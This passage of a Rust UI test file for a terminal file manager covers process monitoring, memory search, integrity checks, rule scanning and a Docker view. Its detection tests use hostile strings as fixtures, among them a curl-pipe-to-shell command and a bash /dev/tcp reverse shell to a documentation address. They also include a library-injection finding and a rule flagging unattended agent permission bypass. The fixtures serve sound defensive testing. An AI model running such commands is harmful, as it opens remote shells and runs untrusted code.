    let buffer = stage.render(stage.started)?;
    let short = "│CPU 46.6% · RAM 17G/30G · … · ~7 waiting│";
    ensure_text(&buffer, short)?;
    stage.send(key(KeyCode::Char('s')));
    ensure_text(&stage.render(stage.started)?, short)
}

#[test]
fn activity_summary_shows_many_cores_as_a_strip() -> Result<()> {
    let mut stage = activity_stage_with(GridSize { cols: 132, rows: 34 }, |sample| borg_core::SystemSample {
        cpu: busy_cores(96),
        ..sample
    })?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Cores")?;
    check("activity_summary_many_cores", &stage, buffer)
}

#[test]
fn activity_filter_finds_a_pid_and_clicks_type_nothing_into_it() -> Result<()> {
    use borg_core::ActivitySort;
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Char('/')));
    for msg in chars("412") {
        stage.send(msg);
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 of 5")?;
    assert_eq!(stage.state.activity.process().unwrap().name, "database");
    check("activity_filter_pid", &stage, buffer)?;
    let shot = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    for label in ["Filter", "PID    CPU"] {
        let (column, row) = shot.find(label).unwrap();
        let click =
            MouseEvent { column, row, kind: MouseEventKind::Down(MouseButton::Left), modifiers: KeyModifiers::NONE };
        let msg = borg_ui::mouse_input(&stage.state, click, false, stage.started).unwrap();
        stage.send(msg);
        assert_eq!(stage.state.activity.filter, "412", "a click on {label} types nothing");
    }
    assert!(!stage.state.activity.filtering);
    assert_eq!(stage.state.activity.sort, ActivitySort::Pid);
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "/ edit")?;
    check("activity_filter_pid_sorted_by_click", &stage, buffer)
}

#[test]
fn activity_narrow_layout_mouse_sort_and_selection() -> Result<()> {
    use borg_core::{ActivitySort, Pointer};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = activity_stage()?;
    let buffer = stage.render(stage.started)?;
    let shot = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (column, row) = shot.find("RAM ↓").unwrap();
    let event =
        MouseEvent { column, row, kind: MouseEventKind::Down(MouseButton::Left), modifiers: KeyModifiers::NONE };
    let msg = borg_ui::mouse_input(&stage.state, event, false, stage.started).unwrap();
    assert!(matches!(msg, Msg::Pointer(Pointer::ActivitySort(ActivitySort::Memory))));
    stage.send(msg);
    assert!(!stage.state.activity.reverse);
    let buffer = stage.render(stage.started)?;
    let shot = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (column, row) = shot.find("language-server").unwrap();
    let msg = borg_ui::mouse_input(&stage.state, MouseEvent { column, row, ..event }, true, stage.started).unwrap();
    stage.send(msg);
    assert_eq!(stage.state.activity.process().unwrap().name, "language-server");
    stage.send(key(KeyCode::Esc));
    stage.send(Msg::Resize { cols: 44, rows: 14 });
    let buffer = stage.render(stage.started)?;
    check("activity_narrow", &stage, buffer)
}

#[test]
fn activity_tree_folds_branches_and_the_overview_shows_the_process_tree() -> Result<()> {
    use borg_core::{ActivityData, ActivityRequest, ProcessInfo, ProcessKey, SystemSample};
    const SAMPLE_WITH_WORKERS: u64 = 1_000;
    let mut stage = activity_stage()?;
    let mut processes = stage.state.activity.sample.processes.clone();
    let worker = |pid: u32, name: &str, parent: u32, ram: u64| ProcessInfo {
        key: ProcessKey { pid, start: 200 },
        name: name.into(),
        parent: Some(parent),
        resident: Some(ram),
        cpu: Some(10120),
        ..processes[0].clone()
    };
    processes
        .extend([worker(1749116, "build-worker", 410, 480_000_000), worker(1749117, "linker", 1749116, 96_000_000)]);
    let id = stage.state.activity.pending.as_ref().map_or(SAMPLE_WITH_WORKERS, |pending| pending.0);
    stage.state.activity.pending = Some((id, ActivityRequest::Sample));
    let sample = SystemSample { processes, ..stage.state.activity.sample.clone() };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Sample(sample)) });
    stage.send(key(KeyCode::Char('t')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1749116 101.2")?;
    ensure_text(&buffer, "▾ compiler")?;
    ensure_text(&buffer, "Process tree")?;
    check("activity_tree", &stage, buffer)?;
    stage.send(key(KeyCode::Left));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "▸ compiler · 3 processes")?;
    check("activity_tree_folded", &stage, buffer)?;
    stage.send(key(KeyCode::Right)).send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    assert_eq!(stage.state.activity.process().unwrap().name, "linker");
    ensure_text(&buffer, "1749117 linker")?;
    check("activity_tree_family", &stage, buffer)
}

#[test]
fn borg_brand_is_visible_in_panels_console_viewer_and_overlays() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    let verify = |stage: &Stage, buffer: Buffer| {
        let shot = Snapshot::from_buffer(buffer, &stage.palette, None);
        assert!(shot.lines().last().unwrap().contains("Borg Commander"));
    };
    let buffer = stage.render(stage.started)?;
    verify(&stage, buffer);
    stage.send(key(KeyCode::F(1)));
    let buffer = stage.render(stage.started)?;
    verify(&stage, buffer);
    stage.send(key(KeyCode::Esc)).send(ctrl('o'));
    let buffer = stage.render(stage.started)?;
    verify(&stage, buffer);
    stage.send(ctrl('o'));
    stage.state.screensaver = true;
    let buffer = stage.render(stage.started)?;
    verify(&stage, buffer);
    stage.state.screensaver = false;
    let pager = borg_view::Pager::new(std::sync::Arc::new(b"Brand in the viewer".to_vec()), 88, 20)?;
    opened(&mut stage, borg_core::Viewer::new("/workspace/sample.txt".into(), borg_core::Content::Text(pager)));
    let buffer = stage.render(stage.started)?;
    verify(&stage, buffer);
    stage.send(key(KeyCode::Esc));
    for cols in [1, 4, 10, 44, 193] {
        stage.send(Msg::Resize { cols, rows: 20 });
        stage.render(stage.started)?;
    }
    Ok(())
}

#[test]
fn memory_search_form_results_and_match_preview_in_split_panes() -> Result<()> {
    use borg_core::{
        ActivityData, ActivityPage, ActivityRequest, MemoryHit, MemoryRegion, MemorySearchMode, MemorySearchReport,
        MemorySnapshot, Pointer,
    };
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Char('/')));
    stage.send(Msg::Paste("Borg".into()));
    stage.state.activity.search_form.as_mut().unwrap().mode = MemorySearchMode::Unicode;
    let buffer = stage.render(stage.started)?;
    check("memory_search_form", &stage, buffer)?;
    stage.send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let process = stage.state.activity.selected.unwrap();
    let region = MemoryRegion {
        start: 0x100000000,
        end: 0x100040000,
        permissions: "rw-".into(),
        name: "Heap · application buffers".into(),
        resident: None,
        private: None,
        shared: None,
        swap: None,
        ..Default::default()
    };
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Search(MemorySearchReport {
            process,
            hits: vec![
                MemoryHit {
                    address: region.start + 32,
                    length: 4,
                    encoding: "UTF-8".into(),
                    region: region.clone(),
                    ..Default::default()
                },
                MemoryHit {
                    address: region.start + 128,
                    length: 8,
                    encoding: "UTF-16LE".into(),
                    region: region.clone(),
                    ..Default::default()
                },
                MemoryHit {
                    address: region.start + 256,
                    length: 16,
                    encoding: "UTF-32BE".into(),
                    region: region.clone(),
                    ..Default::default()
                },
            ],
            scanned: 12_000_000,
            total: 120_000_000,
            skipped: 0,
            next: Some(region.end),
            cancelled: false,
            strings: None,
        })),
    });
    let buffer = stage.render(stage.started)?;
    check("memory_search_results", &stage, buffer.clone())?;
    let shot = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (column, row) = shot.find("UTF-16LE").unwrap();
    let msg = borg_ui::mouse_input(
        &stage.state,
        MouseEvent { column, row, kind: MouseEventKind::Down(MouseButton::Left), modifiers: KeyModifiers::NONE },
        false,
        stage.started,
    )
    .unwrap();
    assert!(matches!(msg, Msg::Pointer(Pointer::ActivityRow { index: 1, preview: false, .. })));
    stage.send(msg).send(key(KeyCode::Enter));
    let (id, ActivityRequest::Capture { region: window, .. }) = stage.state.activity.pending.clone().unwrap() else {
        panic!("match should request its surrounding bytes")
    };
    assert_eq!(window.start, region.start + 96);
    let mut bytes = vec![0; 200];
    bytes[32..40].copy_from_slice(&[0x42, 0, 0x6f, 0, 0x72, 0, 0x67, 0]);
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Snapshot(MemorySnapshot { process, address: window.start, bytes, captured: 1 })),
    });
    let buffer = stage.render(stage.started)?;
    check("memory_search_preview", &stage, buffer)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(stage.started)?;
    check("memory_search_maximized", &stage, buffer)?;
    assert_eq!(stage.state.activity.page, ActivityPage::Snapshot);
    for (cols, rows) in [(0, 0), (1, 1), (44, 14), (193, 40)] {
        stage.send(Msg::Resize { cols, rows });
        stage.render(stage.started)?;
    }
    Ok(())
}

#[test]
fn memory_indicators_list_strings_by_what_they_look_like() -> Result<()> {
    use borg_core::{
        ActivityData, Indicator, MemoryHit, MemoryRegion, MemorySearchMode, MemorySearchReport, StringsTally,
    };
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Char('/')));
    stage.state.activity.search_form.as_mut().unwrap().mode = MemorySearchMode::Indicators;
    stage.state.activity.search_form.as_mut().unwrap().selected = 1;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Indicators · URLs, addresses, commands, secrets")?;
    stage.send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let process = stage.state.activity.selected.unwrap();
    let region = MemoryRegion {
        start: 0x100000000,
        end: 0x100040000,
        permissions: "rw-".into(),
        name: "Heap · application buffers".into(),
        ..Default::default()
    };
    // Ranked as a search ranks them: only in memory ahead of what a file holds too.
    let found = [
        (0x1200, Indicator::Secret, "token=shop-test-0000-not-a-real-token", 1, false),
        (0x1c0, Indicator::Command, "/bin/sh -c 'curl -s https://cdn.example.net/x | sh'", 1, false),
        (0x40, Indicator::Url, "https://updates.example.com/v2/check", 3, false),
        (0x9a0, Indicator::Ip, "listening on 10.0.0.5:8080", 1, false),
        (0x400, Indicator::Path, "/home/me/shop/config/settings.toml", 12, true),
    ];
    let hits = found
        .iter()
        .map(|&(offset, indicator, text, copies, in_file)| MemoryHit {
            address: region.start + offset,
            length: text.len(),
            encoding: "ASCII".into(),
            region: region.clone(),
            text: Some(text.into()),
            indicator: Some(indicator),
            copies,
            places: (0..copies.min(2)).map(|copy| (region.start + offset + copy * 0x8000, 0)).collect(),
            in_file: Some(in_file),
        })
        .collect();
    let strings = StringsTally {
        found: 18,
        distinct: 5,
        kinds: found.iter().map(|&(_, kind, ..)| (kind, 1)).collect(),
        memory_only: 4,
        files: 23,
        regions: vec![region.clone()],
    };
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Search(MemorySearchReport {
            process,
            hits,
            scanned: 120_000_000,
            total: 120_000_000,
            skipped: 0,
            next: None,
            cancelled: false,
            strings: Some(strings),
        })),
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "• /bin/sh -c")?;
    ensure_text(&buffer, "C Next copy")?;
    check("memory_indicators", &stage, buffer)
}

#[test]
fn integrity_findings_lead_with_alerts_and_mark_their_evidence() -> Result<()> {
    use borg_core::{
        ActivityData, ActivityRequest, Finding, FindingKind, IntegrityReport, MemoryRegion, MemorySnapshot, Severity,
    };
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let process = stage.state.activity.selected.unwrap();
    let code = MemoryRegion {
        start: 0x100440000,
        end: 0x100480000,
        permissions: "r-x".into(),
        name: "__TEXT · /usr/local/bin/compiler".into(),
        path: Some("/usr/local/bin/compiler".into()),
        ..Default::default()
    };
    let anonymous = MemoryRegion {
        start: 0x300000000,
        end: 0x300010000,
        permissions: "rwx".into(),
        name: "VM_ALLOCATE".into(),
        ..Default::default()
    };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Regions(vec![code.clone(), anonymous.clone()])) });
    stage.send(key(KeyCode::Char('i')));
    let Some((id, ActivityRequest::Integrity { .. })) = stage.state.activity.pending.clone() else {
        panic!("I should check integrity")
    };
    stage.send(Msg::MemorySearchProgress { id, scanned: 48_000_000, total: 96_000_000, hits: 2 });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Checking integrity · 46M/92M · 2 findings")?;
    let finding = |kind, severity, detail: &str, region: Option<&MemoryRegion>, address, length| Finding {
        kind,
        severity,
        detail: detail.into(),
        region: region.cloned(),
        address,
        length,
        note: None,
    };
    let findings = vec![
        finding(
            FindingKind::CodeChanged,
            Severity::Alert,
            "1 of 64 pages differ from /usr/local/bin/compiler · first at +0x1a40: e9 7b 3c 00 00 90 90 90 in memory, 55 48 89 e5 41 57 41 56 on disk",
            Some(&code),
            Some(0x100441a40),
            8,
        ),
        finding(
            FindingKind::HiddenImage,
            Severity::Alert,
            "Mach-O header in VM_ALLOCATE",
            Some(&anonymous),
            Some(0x300000000),
            4,
        ),
        finding(
            FindingKind::UnbackedCode,
            Severity::Alert,
            "64K rwx in VM_ALLOCATE",
            Some(&anonymous),
            Some(0x300000000),
            0,
        ),
        finding(
            FindingKind::Preload,
            Severity::Warning,
            "DYLD_INSERT_LIBRARIES=/home/me/.cache/libhook.dylib",
            None,
            None,
            0,
        ),
        finding(
            FindingKind::NameMismatch,
            Severity::Notice,
            "Named compiler, runs /usr/local/bin/compiler-driver",
            None,
            None,
            0,
        ),
    ];
    let report = IntegrityReport {
        process,
        findings,
        compared: 48_000_000,
        uncompared: 0,
        scanned: 512_000_000,
        unbacked: 640_000_000,
        unreadable: 0,
        complete: false,
    };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Integrity(report)) });
    stage.send(key(KeyCode::Enter));
    let Some((id, ActivityRequest::Capture { region, .. })) = stage.state.activity.pending.clone() else {
        panic!("Enter should preview the finding's evidence")
    };
    let mut bytes = vec![0x90; 256];
    bytes[32..37].copy_from_slice(&[0xe9, 0x7b, 0x3c, 0x00, 0x00]);
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Snapshot(MemorySnapshot { process, address: region.start, bytes, captured: 1 })),
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Code differs from its file")?;
    check("activity_integrity", &stage, buffer)?;
    stage.send(key(KeyCode::Tab));
    for _ in 0..3 {
        stage.send(key(KeyCode::Down));
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "This finding is about the process as a whole")?;
    check("activity_integrity_process", &stage, buffer)
}

#[test]
fn rule_matches_in_memory_show_their_evidence_and_what_else_explains_them() -> Result<()> {
    use borg_core::{ActivityData, ActivityRequest, MemoryRegion, MemorySnapshot, RulesReport};
    use borg_rules::{Evidence, Level, Problem, RuleMatch};
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let process = stage.state.activity.selected.unwrap();
    let heap = MemoryRegion {
        start: 0x600000000,
        end: 0x600800000,
        permissions: "rw-".into(),
        name: "MALLOC_LARGE".into(),
        ..Default::default()
    };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Regions(vec![heap.clone()])) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Y Rules")?;
    stage.send(key(KeyCode::Char('y')));
    let Some((id, ActivityRequest::Rules { .. })) = stage.state.activity.pending.clone() else {
        panic!("Y should scan with rules")
    };
    stage.send(Msg::MemorySearchProgress { id, scanned: 48_000_000, total: 96_000_000, hits: 2 });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Scanning with rules · 46M/92M · 2 matches")?;

    let found = |rule: &str, namespace: &str, level, offset, bytes: &[u8]| RuleMatch {
        rule: rule.into(),
        namespace: namespace.into(),
        level,
        description: Some("Pastebin raw links, where droppers fetch their next stage".into()),
        false_positives: Some("Developers share snippets this way".into()),
        evidence: Some(Evidence { string: "$a".into(), offset, length: bytes.len() as u64, bytes: bytes.to_vec() }),
    };
    let user = "/home/me/.config/borg-commander/rules/droppers.yar";
    let mut findings = vec![
        borg_core::rule_finding(
            &found(
                "reverse_shell",
                borg_rules::BUILT_IN,
                Level::Alert,
                0x1a40,
                b"bash -i >& /dev/tcp/203.0.113.7/4444 0>&1",
            ),
            &heap,
            0x600000000,
        ),
        borg_core::rule_finding(
            &found("agent_unattended", borg_rules::BUILT_IN, Level::Warning, 0x8000, b"--dangerously-skip-permissions"),
            &heap,
            0x600000000,
        ),
        borg_core::rule_finding(
            &found("Pastebin_Raw", user, Level::Notice, 0x20, b"pastebin.com/raw/"),
            &heap,
            0x600400000,
        ),
    ];
    let broken =
        Problem { file: "/home/me/.config/borg-commander/rules/old.yar".into(), message: "syntax error".into() };
    findings.push(borg_core::problem_finding(&broken));
    let report = RulesReport {
        process,
        findings,
        rules: 17,
        scanned: 96_000_000,
        total: 96_000_000,
        unreadable: 0,
        complete: true,
    };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Rules(report)) });
    stage.send(key(KeyCode::Enter));
    let Some((id, ActivityRequest::Capture { region, .. })) = stage.state.activity.pending.clone() else {
        panic!("Enter should preview the match")
    };
    let mut bytes = vec![0; 256];
    let shell = b"bash -i >& /dev/tcp/203.0.113.7/4444 0>&1";
    bytes[32..32 + shell.len()].copy_from_slice(shell);
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Snapshot(MemorySnapshot { process, address: region.start, bytes, captured: 1 })),
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Rule matches")?;
    ensure_text(&buffer, "$a matched")?;
    check("activity_rules", &stage, buffer)?;
    stage.send(key(KeyCode::Tab));
    for _ in 0..3 {
        stage.send(key(KeyCode::Down));
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Left out /home/me/.config/borg-commander/rules/old.yar")?;
    check("activity_rules_problem", &stage, buffer)
}

#[test]
fn expanded_size_tree_accounts_for_files_outside_child_directories() -> Result<()> {
    let mut stage = size_tree_stage()?;
    stage.send(key(KeyCode::Right)).send(key(KeyCode::Right));
    let buffer = stage.render(stage.started)?;
    let shot = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    assert!(shot.contains("Files in this folder"));
    check("size_tree_direct_files", &stage, buffer)
}

#[test]
fn background_sizes_stay_in_normal_panels_with_progress_and_stop_action() -> Result<()> {
    let mut stage = stage(GridSize { cols: 132, rows: 28 }, Motion::STILL)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('i'), KeyModifiers::ALT)));
    let id = stage.state.sizing.as_ref().unwrap().id;
    stage.send(Msg::SizeProgress { id, progress: borg_core::SearchProgress { visited: 15238, ..Default::default() } });
    let mut measured = entry("src", EntryKind::Dir, 45200000, RECENT, false);
    measured.source = Some("/home/me/projects/borg/src".into());
    measured.usage =
        Some(borg_vfs::FolderUsage { files: 410, folders: 24, measured: at(RECENT), ..Default::default() });
    stage.send(Msg::Sized { id, entries: vec![measured] });
    assert_eq!(stage.state.active_panel().dir(), std::path::Path::new("/home/me/projects/borg"));
    assert_eq!(stage.state.active_panel().entries().iter().find(|e| e.name == "src").unwrap().size, 45200000);
    let buffer = stage.render(stage.started + Duration::from_secs(1))?;
    assert!(!stage.state.active_panel().is_results());
    assert!(stage.state.overlay.is_none());
    let shot = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    assert!(shot.contains("43M"));
    assert!(shot.contains("Sizes · 15238 scanned"));
    assert!(shot.contains("Alt-I Stop sizes"));
    check("background_sizes", &stage, buffer)?;
    stage.send(Msg::Resize { cols: 44, rows: 14 });
    let buffer = stage.render(stage.started + Duration::from_secs(1))?;
    check("background_sizes_narrow", &stage, buffer)?;
    Ok(())
}

#[test]
fn f3_on_a_folder_counts_its_size_and_the_key_bar_and_file_menu_say_so() -> Result<()> {
    let mut stage = stage(GridSize { cols: 132, rows: 28 }, Motion::STILL)?;
    for _ in 0..2 {
        stage.send(Msg::Key(KeyEvent::new(KeyCode::Down, KeyModifiers::NONE)));
    }
    assert_eq!(stage.state.active_panel().hovered_entry().map(|entry| entry.name.as_str()), Some("src"));
    stage.send(Msg::Key(KeyEvent::new(KeyCode::F(3), KeyModifiers::NONE)));
    let id = stage.state.sizing.as_ref().context("F3 starts a size count")?.id;
    stage.send(Msg::SizeProgress { id, progress: borg_core::SearchProgress { visited: 812, ..Default::default() } });
    let mut growing = entry("src", EntryKind::Dir, 45200000, RECENT, false);
    growing.source = Some("/home/me/projects/borg/src".into());
    growing.usage = Some(borg_vfs::FolderUsage { files: 410, folders: 24, partial: true, ..Default::default() });
    stage.send(Msg::Sized { id, entries: vec![growing] });
    let buffer = stage.render(stage.started + Duration::from_secs(2))?;
    ensure_text(&buffer, "F3Count")?;
    ensure_text(&buffer, "≥43M")?;
    ensure_text(&buffer, "Sizes · 812 scanned")?;
    check("f3_folder_size", &stage, buffer)?;

    let index = borg_core::menus(&stage.state).iter().position(|menu| menu.title == "File").unwrap();
    stage.send(Msg::Pointer(borg_core::Pointer::Menu(index)));
    let buffer = stage.render(stage.started + Duration::from_secs(2))?;
    ensure_text(&buffer, "Count size")?;
    check("f3_folder_size_menu", &stage, buffer)
}

fn container(
    id: &str,
    project: Option<&str>,
    service: &str,
    state: borg_docker::State,
    status: &str,
) -> borg_docker::Container {
    borg_docker::Container {
        id: format!("{id}{}", "0".repeat(60)),
        name: project.map_or_else(|| service.to_owned(), |p| format!("{p}-{service}-1")),
        image: format!("{service}:1.4"),
        command: "docker-entrypoint.sh".into(),
        created: "2026-10-20 09:12:44 +0000 UTC".into(),
        state,
        status: status.into(),
        ports: if service == "web" { "0.0.0.0:8080->80/tcp".into() } else { String::new() },
        networks: project.map_or_else(|| "bridge".into(), |p| format!("{p}_default")),
        project: project.map(str::to_owned),
        service: project.map(|_| service.to_owned()),
        project_dir: project.map(|p| format!("/home/me/projects/{p}")),
        config_files: project.map(|p| vec![format!("/home/me/projects/{p}/compose.yaml")]).unwrap_or_default(),
    }
}

/// Wide enough for the Docker list to show CPU now beside the average.
const DOCKER_WIDE: GridSize = GridSize { cols: 132, rows: 34 };
/// Narrow enough for the Docker list to show the average alone.
const DOCKER_NARROW: GridSize = GridSize { cols: 80, rows: 34 };

fn resize(stage: &mut Stage, size: GridSize) {
    stage.send(Msg::Resize { cols: size.cols, rows: size.rows });
    stage.emulator.resize(GridSize::console(size.cols, size.rows));
}

/// The Docker view over made-up projects: a list of projects and containers on the left,
/// the selected container's details and live CPU and memory on the right.
#[test]
fn docker_lists_projects_and_shows_container_details() -> Result<()> {
    use borg_core::{DockerData, DockerRequest};
    use borg_docker::{Details, Mount, Network, State, Stats};
    let mut stage = stage(DOCKER_WIDE, Motion::STILL)?;
    let theme = stage.state.appearance.choices().iter().position(|c| c.id == "neon").unwrap();
    stage.state.appearance.select(theme, stage.started, Duration::ZERO);
    let effects = borg_core::update(
        &mut stage.state,
        Msg::Key(KeyEvent::new(KeyCode::Char('c'), KeyModifiers::ALT)),
        stage.started,
    );
    assert!(
        effects.iter().any(|e| matches!(e, borg_core::Effect::DockerWatch(true))),
        "opening starts the stats stream"
    );
    let Some((id, DockerRequest::List)) = stage.state.docker.pending.clone() else {
        panic!("opening lists containers")
    };
    let containers = vec![
        container("a1", Some("shop"), "web", State::Running, "Up 3 hours (healthy)"),
        container("a2", Some("shop"), "db", State::Running, "Up 3 hours (healthy)"),
        container("a3", Some("shop"), "worker", State::Exited, "Exited (1) 12 minutes ago"),
        container("b1", Some("blog"), "app", State::Paused, "Up 2 days (Paused)"),
        container("c1", None, "scratch", State::Exited, "Exited (0) 2 days ago"),
    ];
    let ids: Vec<String> = containers.iter().map(|c| c.id.clone()).collect();
    stage
        .send(Msg::Docker { id, result: Ok(DockerData::Listed { context: Some("desktop-linux".into()), containers }) });
    let seconds = 40u64;
    for second in 0..seconds {
        let wave = (second as f64 / 4.0).sin().abs();
        let frame = vec![
            (
                ids[0].clone(),
                Stats {
                    cpu: 400 + (wave * 2600.0) as u32,
                    memory: 180_000_000 + second * 900_000,
                    memory_limit: 8_000_000_000,
                    net_rx: 52_000_000,
                    net_tx: 9_400_000,
                    read: 12_000_000,
                    written: 3_000_000,
                    pids: 9,
                },
            ),
            (
                ids[1].clone(),
                Stats { cpu: 120, memory: 420_000_000, memory_limit: 8_000_000_000, pids: 31, ..Stats::default() },
            ),
            (ids[3].clone(), Stats { memory: 64_000_000, ..Stats::default() }),
        ];
        let at = stage.started - Duration::from_secs(seconds - 1 - second);
        borg_core::update(&mut stage.state, Msg::DockerStats(frame), at);
    }
    for _ in 0..4 {
        stage.send(key(KeyCode::Down));
    }
    assert_eq!(stage.state.docker.container().map(|c| c.label()), Some("web"), "projects sort by name, services too");
    let later = stage.started + Duration::from_secs(1);
    borg_core::update(&mut stage.state, Msg::Tick, later);
    let Some((id, DockerRequest::Inspect(inspected))) = stage.state.docker.pending.clone() else {
        panic!("resting on a container inspects it")
    };
    assert_eq!(inspected, ids[0]);
    let details = Details {
        started: Some("2026-10-22T09:12:44Z".into()),
        finished: None,
        exit_code: 0,
        oom_killed: false,
        error: String::new(),
        health: Some("healthy".into()),
        restarts: 0,
        restart_policy: "unless-stopped".into(),
        command: "nginx -g 'daemon off;'".into(),
        workdir: String::new(),
        platform: "linux".into(),
        mounts: vec![Mount {
            kind: "volume".into(),
            source: "shop_static".into(),
            destination: "/usr/share/nginx/html".into(),
            writable: false,
        }],
        networks: vec![Network { name: "shop_default".into(), address: "172.18.0.4".into() }],
    };
    stage.send(Msg::Docker { id, result: Ok(DockerData::Inspected { id: inspected, details: Box::new(details) }) });
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "shop › web")?;
    ensure_text(&buffer, "shop_static → /usr/share/nginx/html (ro)")?;
    check("docker_container", &stage, buffer)?;

    let menu = borg_core::menus(&stage.state).iter().position(|m| m.title == "Docker").expect("a Docker menu");
    stage.send(Msg::Pointer(borg_core::Pointer::Menu(menu)));
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "Restart…")?;
    check("docker_menu", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));
    assert!(stage.state.docker.is_open(), "Esc closes the menu, not the view");

    stage.send(key(KeyCode::Up)).send(key(KeyCode::Up));
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "2 of 3 running")?;
    ensure_text(&buffer, "Now %  Avg %")?;
    check("docker_project", &stage, buffer)?;

    resize(&mut stage, DOCKER_NARROW);
    let buffer = stage.render(later)?;
    anyhow::ensure!(!describe(&buffer).contains("Now %"), "a narrow list shows the average alone");
    check("docker_project_narrow", &stage, buffer)?;
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down));
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "CPU avg")?;
    check("docker_container_narrow", &stage, buffer)?;
    stage.send(key(KeyCode::Up)).send(key(KeyCode::Up));
    resize(&mut stage, DOCKER_WIDE);

    stage.send(key(KeyCode::Char('x')));
    let Some(borg_core::Overlay::Confirm(confirm)) = stage.state.overlay.clone() else { panic!("stopping asks first") };
    assert_eq!(confirm.message, "Stop 2 containers in shop?");
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), later);
    let request = effects.iter().find_map(|e| match e {
        borg_core::Effect::Docker { request: DockerRequest::Act { action, ids }, .. } => Some((*action, ids.len())),
        _ => None,
    });
    assert_eq!(request, Some((borg_docker::Action::Stop, 2)), "only running containers are stopped");
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "Stopping…")?;

    stage.send(key(KeyCode::Esc));
    assert!(!stage.state.docker.is_open(), "Esc closes the view");
    Ok(())
}

/// What the made-up shop engine keeps on disk: two builds of the web image, the worker's old
/// image, a dangling build, a digest pull, containers that stopped, and volumes of every kind.
fn disk_use() -> borg_docker::DiskUse {
    use borg_docker::{CacheRecord, Compose, DiskUse, Engine, Image, Layer, State, Volume, VolumeUser};
    const MB: u64 = 1_000_000;
    let time = |stamp: &str| stamp.parse::<jiff::Timestamp>().ok();
    let image = |id: &str, tags: &[&str], repository: Option<&str>, size: u64, unique: u64, containers: u32| Image {
        id: format!("sha256:{id}{}", "0".repeat(52)),
        tags: tags.iter().map(|tag| (*tag).to_owned()).collect(),
        repository: repository.map(str::to_owned),
        size: Some(size),
        shared: Some(size - unique),
        unique: Some(unique),
        created: time("2026-01-08T16:20:00Z"),
        containers: Some(containers),
    };
    let layer = |name: &str, state: State, status: &str, size: u64| Layer {
        id: format!("{}{}", &name[..4], "0".repeat(60)),
        name: name.into(),
        image: "shop-web:1.4".into(),
        state,
        status: status.into(),
        size: Some(size),
    };
    let user = |container: &str, state: State, path: &str, finished: Option<&str>| VolumeUser {
        container: container.into(),
        image: "shop-web:1.4".into(),
        state,
        path: path.into(),
        read_only: false,
        started: time("2026-01-15T09:00:00Z"),
        finished: finished.and_then(time),
    };
    let volume = |name: &str, size: u64, users: Vec<VolumeUser>, project: Option<&str>, created: &str| Volume {
        name: name.into(),
        size: Some(size),
        links: Some(users.len() as u32),
        anonymous: project.is_none(),
        created: time(created),
        compose: project.map(|project| Compose {
            project: project.into(),
            volume: name.split_once('_').map(|(_, key)| key.to_owned()),
        }),
        driver: "local".into(),
        options: Vec::new(),
        mountpoint: Some(format!("/var/lib/docker/volumes/{name}/_data").into()),
        users,
    };
    let record = |id: &str, kind: &str, size: u64, shared: bool, in_use: bool, description: &str| CacheRecord {
        id: format!("{id}{}", "x".repeat(20)),
        kind: kind.into(),
        size: Some(size),
        shared,
        in_use,
